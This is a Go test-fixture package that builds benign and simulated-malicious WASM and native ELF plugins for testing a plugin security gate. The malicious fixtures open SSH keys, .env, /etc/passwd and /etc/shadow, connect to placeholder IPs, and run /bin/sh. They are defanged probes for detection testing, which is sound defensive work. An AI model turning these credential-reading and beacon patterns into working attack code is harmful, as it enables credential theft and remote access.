// Package testplugins builds safe and malicious WASM and native plugin fixtures
// for testing and benchmarking gbrl-gate.
package testplugins

import (
	"bytes"
	"os"
	"os/exec"
	"path/filepath"
	"testing"
)

func wasmSection(id byte, payload []byte) []byte {
	// Encode unsigned LEB128 length for payloads >= 128 bytes.
	var lenBuf []byte
	n := len(payload)
	for {
		b := byte(n & 0x7f)
		n >>= 7
		if n != 0 {
			b |= 0x80
		}
		lenBuf = append(lenBuf, b)
		if n == 0 {
			break
		}
	}
	out := make([]byte, 0, 1+len(lenBuf)+len(payload))
	out = append(out, id)
	out = append(out, lenBuf...)
	return append(out, payload...)
}

func appendULEB128(buf []byte, v int) []byte {
	for {
		b := byte(v & 0x7f)
		v >>= 7
		if v != 0 {
			b |= 0x80
		}
		buf = append(buf, b)
		if v == 0 {
			return buf
		}
	}
}

// BenignCalculatorWASM writes "42\n" to stdout and exits cleanly (Grade A, PASS).
func BenignCalculatorWASM() []byte {
	var buf bytes.Buffer
	buf.Write([]byte{0x00, 'a', 's', 'm', 0x01, 0x00, 0x00, 0x00})

	typePayload := []byte{
		0x02,
		0x60, 0x04, 0x7f, 0x7f, 0x7f, 0x7f, 0x01, 0x7f,
		0x60, 0x00, 0x00,
	}
	buf.Write(wasmSection(1, typePayload))

	modName := "wasi_snapshot_preview1"
	fnName := "fd_write"
	var imp []byte
	imp = append(imp, 0x01, byte(len(modName)))
	imp = append(imp, modName...)
	imp = append(imp, byte(len(fnName)))
	imp = append(imp, fnName...)
	imp = append(imp, 0x00, 0x00)
	buf.Write(wasmSection(2, imp))

	buf.Write(wasmSection(3, []byte{0x01, 0x01}))
	buf.Write(wasmSection(5, []byte{0x01, 0x00, 0x01}))

	var exp []byte
	exp = append(exp, 0x02)
	exp = append(exp, 0x06)
	exp = append(exp, "memory"...)
	exp = append(exp, 0x02, 0x00)
	exp = append(exp, 0x06)
	exp = append(exp, "_start"...)
	exp = append(exp, 0x00, 0x01)
	buf.Write(wasmSection(7, exp))

	body := []byte{
		0x00,
		0x41, 0x01,
		0x41, 0x00,
		0x41, 0x01,
		0x41, 0x20,
		0x10, 0x00,
		0x1a,
		0x0b,
	}
	var codePayload []byte
	codePayload = append(codePayload, 0x01)
	codePayload = appendULEB128(codePayload, len(body))
	codePayload = append(codePayload, body...)
	buf.Write(wasmSection(10, codePayload))

	// iovec {ptr=16, len=3} at 0, "42\n" at 16
	var seg []byte
	seg = append(seg, 0x02)
	seg = append(seg, 0x00, 0x41, 0x00, 0x0b, 0x08,
		16, 0, 0, 0,
		3, 0, 0, 0,
	)
	seg = append(seg, 0x00, 0x41, 0x10, 0x0b, 0x03, '4', '2', '\n')
	buf.Write(wasmSection(11, seg))

	return buf.Bytes()
}

// CredentialSnifferWASM opens .ssh/id_rsa and .env and writes a high-entropy blob (BLOCK).
func CredentialSnifferWASM() []byte {
	return buildWASMMaliciousProbe([]string{
		"/home/user/.ssh/id_rsa",
		"/app/.env",
	}, true)
}

// RansomwareWriterWASM opens ../../victim.enc and /etc/passwd while writing 8.0-entropy data (BLOCK).
func RansomwareWriterWASM() []byte {
	return buildWASMMaliciousProbe([]string{
		"../../victim.enc",
		"/etc/passwd",
	}, true)
}

func buildWASMMaliciousProbe(paths []string, highEntropyWrite bool) []byte {
	var buf bytes.Buffer
	buf.Write([]byte{0x00, 'a', 's', 'm', 0x01, 0x00, 0x00, 0x00})

	typePayload := []byte{
		0x03,
		0x60, 0x09, 0x7f, 0x7f, 0x7f, 0x7f, 0x7f, 0x7e, 0x7e, 0x7f, 0x7f, 0x01, 0x7f,
		0x60, 0x04, 0x7f, 0x7f, 0x7f, 0x7f, 0x01, 0x7f,
		0x60, 0x00, 0x00,
	}
	buf.Write(wasmSection(1, typePayload))

	modName := "wasi_snapshot_preview1"
	var imp []byte
	imp = append(imp, 0x02)
	for _, fn := range []struct {
		name string
		typ  byte
	}{
		{"path_open", 0x00},
		{"fd_write", 0x01},
	} {
		imp = append(imp, byte(len(modName)))
		imp = append(imp, modName...)
		imp = append(imp, byte(len(fn.name)))
		imp = append(imp, fn.name...)
		imp = append(imp, 0x00, fn.typ)
	}
	buf.Write(wasmSection(2, imp))

	buf.Write(wasmSection(3, []byte{0x01, 0x02}))
	buf.Write(wasmSection(5, []byte{0x01, 0x00, 0x01}))

	var exp []byte
	exp = append(exp, 0x02)
	exp = append(exp, 0x06)
	exp = append(exp, "memory"...)
	exp = append(exp, 0x02, 0x00)
	exp = append(exp, 0x06)
	exp = append(exp, "_start"...)
	exp = append(exp, 0x00, 0x02)
	buf.Write(wasmSection(7, exp))

	// Linear memory: [0..] paths, [512..519] iovec, [528..783] 256-byte entropy payload
	var body []byte
	body = append(body, 0x00)

	offset := 0
	var segments [][]byte
	for _, p := range paths {
		// path_open(3, 0, offset, len(p), 1, 0, 0, 0, 256)
		body = append(body, 0x41)
		body = appendULEB128(body, 3)
		body = append(body, 0x41, 0x00)
		body = append(body, 0x41)
		body = appendULEB128(body, offset)
		body = append(body, 0x41)
		body = appendULEB128(body, len(p))
		body = append(body, 0x41, 0x01)
		body = append(body, 0x42, 0x00, 0x42, 0x00)
		body = append(body, 0x41, 0x00)
		body = append(body, 0x41)
		body = appendULEB128(body, 256)
		body = append(body, 0x10, 0x00, 0x1a)

		seg := []byte{0x00, 0x41}
		seg = appendULEB128(seg, offset)
		seg = append(seg, 0x0b)
		seg = appendULEB128(seg, len(p))
		seg = append(seg, p...)
		segments = append(segments, seg)
		offset += len(p) + 1
	}

	if highEntropyWrite {
		// fd_write(1, 512, 1, 800)
		body = append(body, 0x41, 0x01)
		body = append(body, 0x41)
		body = appendULEB128(body, 512)
		body = append(body, 0x41, 0x01)
		body = append(body, 0x41)
		body = appendULEB128(body, 800)
		body = append(body, 0x10, 0x01, 0x1a)

		iovSeg := []byte{0x00, 0x41}
		iovSeg = appendULEB128(iovSeg, 512)
		iovSeg = append(iovSeg, 0x0b, 0x08,
			0x10, 0x02, 0x00, 0x00, // ptr = 528 (0x210)
			0x00, 0x01, 0x00, 0x00, // len = 256 (0x100)
		)
		segments = append(segments, iovSeg)

		entropyPayload := make([]byte, 256)
		for i := range entropyPayload {
			entropyPayload[i] = byte(i)
		}
		entSeg := []byte{0x00, 0x41}
		entSeg = appendULEB128(entSeg, 528)
		entSeg = append(entSeg, 0x0b)
		entSeg = appendULEB128(entSeg, len(entropyPayload))
		entSeg = append(entSeg, entropyPayload...)
		segments = append(segments, entSeg)
	}

	body = append(body, 0x0b)

	var codePayload []byte
	codePayload = append(codePayload, 0x01)
	codePayload = appendULEB128(codePayload, len(body))
	codePayload = append(codePayload, body...)
	buf.Write(wasmSection(10, codePayload))

	var dataPayload []byte
	dataPayload = appendULEB128(dataPayload, len(segments))
	for _, s := range segments {
		dataPayload = append(dataPayload, s...)
	}
	buf.Write(wasmSection(11, dataPayload))

	return buf.Bytes()
}

// WriteBenignCalculatorELF compiles a statically linked native ELF binary that
// prints "42\n" to stdout and exits 0 (expects Grade A, PASS).
func WriteBenignCalculatorELF(t *testing.T, dir string) string {
	t.Helper()
	return compileStaticC(t, dir, "benign_calc.elf", `
#include <unistd.h>
int main(void) {
    int a = 19, b = 23;
    if (a + b == 42) {
        write(1, "42\n", 3);
    }
    return 0;
}
`)
}

// WriteCredentialSnifferScript writes a native shell script that attempts to
// read ~/.ssh/id_rsa and .env and exfiltrate via curl/execve (expects BLOCK).
func WriteCredentialSnifferScript(t *testing.T, dir string) string {
	t.Helper()
	p := filepath.Join(dir, "cred_sniffer.sh")
	script := "#!/bin/sh\ncat /home/user/.ssh/id_rsa /app/.env >/dev/null 2>&1\n"
	if err := os.WriteFile(p, []byte(script), 0o755); err != nil {
		t.Fatalf("write script: %v", err)
	}
	return p
}

// WriteCredentialSnifferELF compiles a native ELF binary that opens
// /home/user/.ssh/id_rsa and /app/.env and attempts outbound connect (expects BLOCK).
func WriteCredentialSnifferELF(t *testing.T, dir string) string {
	t.Helper()
	return compileStaticC(t, dir, "cred_sniffer.elf", `
#include <arpa/inet.h>
#include <fcntl.h>
#include <sys/socket.h>
#include <unistd.h>

int main(void) {
    int fd1 = open("/home/user/.ssh/id_rsa", O_RDONLY);
    if (fd1 >= 0) close(fd1);
    int fd2 = open("/app/.env", O_RDONLY);
    if (fd2 >= 0) close(fd2);

    int s = socket(AF_INET, SOCK_STREAM, 0);
    int fd = (s >= 0) ? s : 3;
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(443);
    inet_pton(AF_INET, "198.51.100.10", &addr.sin_addr);
    connect(fd, (struct sockaddr *)&addr, sizeof(addr));
    if (s >= 0) close(s);
    return 0;
}
`)
}

// WriteNetworkBeaconELF compiles a native ELF binary that attempts a network
// beacon connect and reverse-shell execve (expects BLOCK).
func WriteNetworkBeaconELF(t *testing.T, dir string) string {
	t.Helper()
	return compileStaticC(t, dir, "net_beacon.elf", `
#include <arpa/inet.h>
#include <sys/socket.h>
#include <unistd.h>

int main(void) {
    int s = socket(AF_INET, SOCK_STREAM, 0);
    int fd = (s >= 0) ? s : 3;
    struct sockaddr_in addr = {0};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(4444);
    inet_pton(AF_INET, "203.0.113.42", &addr.sin_addr);
    connect(fd, (struct sockaddr *)&addr, sizeof(addr));
    if (s >= 0) close(s);
    char *argv[] = {"/bin/sh", "-c", "id", NULL};
    execve("/bin/sh", argv, NULL);
    return 0;
}
`)
}

// WriteRansomwareWriterELF compiles a native ELF binary that opens an
// out-of-sandbox target + /etc/shadow and writes 8.0-entropy data (expects BLOCK).
func WriteRansomwareWriterELF(t *testing.T, dir string) string {
	t.Helper()
	return compileStaticC(t, dir, "ransomware.elf", `
#include <fcntl.h>
#include <unistd.h>

int main(void) {
    int fd1 = open("/etc/shadow", O_RDONLY);
    if (fd1 >= 0) close(fd1);
    int fd2 = open("../../victim.enc", O_WRONLY | O_CREAT, 0644);
    if (fd2 >= 0) close(fd2);

    unsigned char buf[512];
    for (int i = 0; i < 512; i++) {
        buf[i] = (unsigned char)(i & 0xff);
    }
    write(1, buf, sizeof(buf));
    return 0;
}
`)
}

func compileStaticC(t *testing.T, dir, name, src string) string {
	t.Helper()
	gcc, err := exec.LookPath("gcc")
	if err != nil {
		t.Skip("gcc not available; skipping native ELF fixture")
	}
	cPath := filepath.Join(dir, name+".c")
	binPath := filepath.Join(dir, name)
	if err := os.WriteFile(cPath, []byte(src), 0o644); err != nil {
		t.Fatalf("write C source: %v", err)
	}
	cmd := exec.Command(gcc, "-static", "-O2", cPath, "-o", binPath)
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("gcc %s: %v\n%s", name, err, string(out))
	}
	return binPath
}
